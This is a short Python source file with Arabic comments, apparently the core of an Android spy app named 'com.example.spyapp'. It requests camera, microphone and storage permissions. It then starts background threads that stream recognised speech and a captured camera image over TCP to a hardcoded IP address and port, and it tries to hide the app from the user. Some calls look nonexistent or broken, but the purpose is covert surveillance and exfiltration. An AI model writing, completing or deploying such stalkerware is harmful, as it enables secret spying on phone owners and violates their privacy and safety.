import os
import socket
import cv2
import numpy as np
import threading
import time
from android.permissions import request_permissions, Permission
from android.speech import recognize_speech

# تعريف متغيرات الاتصال
HOST = '172.21.37.17'  # ضع عنوان IP لجهازك هنا
PORT = 5000

def start_mic():
    """تسجيل الصوت وإرساله"""
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect((HOST, PORT))
        while True:
            data = recognize_speech()  # محاكاة لتسجيل الصوت
            s.sendall(data.encode())

def start_camera():
    """التقاط صورة عبر الكاميرا وإرسالها"""
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    if ret:
        _, encoded_image = cv2.imencode('.jpg', frame)
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.connect((HOST, PORT))
            s.sendall(encoded_image.tobytes())

def hide_app():
    """إخفاء التطبيق من واجهة المستخدم"""
    os.system("am force-stop com.example.spyapp")

# تشغيل الأذونات عند بدء التشغيل
request_permissions([Permission.CAMERA, Permission.RECORD_AUDIO, Permission.READ_EXTERNAL_STORAGE])

# بدء الخدمات في الخلفية
threading.Thread(target=start_mic).start()
threading.Thread(target=start_camera).start()
hide_app()